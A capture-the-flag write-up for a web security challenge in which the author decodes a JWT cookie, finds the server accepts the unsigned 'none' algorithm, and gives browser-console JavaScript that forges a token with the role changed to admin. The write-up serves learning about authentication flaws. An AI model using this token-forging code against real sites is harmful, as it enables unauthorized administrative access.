# 1.5.1 – Kjeks

**Category:** Web Security  
**Points:** 3  
**Tools:** Browser Developer Tools, JavaScript

## Objective

Gain administrative access to an internal portal using the provided test account.

## Initial Analysis

After logging in, I examined the browser cookies using Developer Tools.

A cookie named `token` contained a JSON Web Token (JWT). After decoding the header and payload, I identified the following values:

**Header:**

```json
{"alg": "HS256", "typ": "JWT"}
```

**Payload:**

```json
{"user": "testbruker", "rolle": "bruker"}
```

<img width="1811" height="276" alt="jwt-decoded" src="https://github.com/user-attachments/assets/abbacef8-bc33-406b-9dd0-bf6eb794d6ae" />


The payload contained a role field, indicating that the token could potentially be used to control access privileges.

## Vulnerability

The server accepted JWTs using the `none` algorithm, allowing an unsigned token to be submitted without a valid cryptographic signature.

This made it possible to modify the role from `bruker` to `admin`.

## Solution

Using the browser console, I generated a modified JWT and replaced the existing cookie:

```javascript
const b64 = o => btoa(JSON.stringify(o))
    .replace(/=/g, '')
    .replace(/\+/g, '-')
    .replace(/\//g, '_');

document.cookie = "token=" +
    b64({alg: "none", typ: "JWT"}) + "." +
    b64({user: "testbruker", rolle: "admin"}) +
    ".; path=/";

location.reload();
```

After refreshing the page, the modified token was accepted and administrative access was granted.

<img width="1796" height="962" alt="admin-access2" src="https://github.com/user-attachments/assets/ddea152d-a350-4a44-b607-6476572b28e8" />
*Successful authentication bypass. Sensitive information has been redacted.*



## Flag

[FLAG REDACTED]

---

[Back to overview](../../README.md)
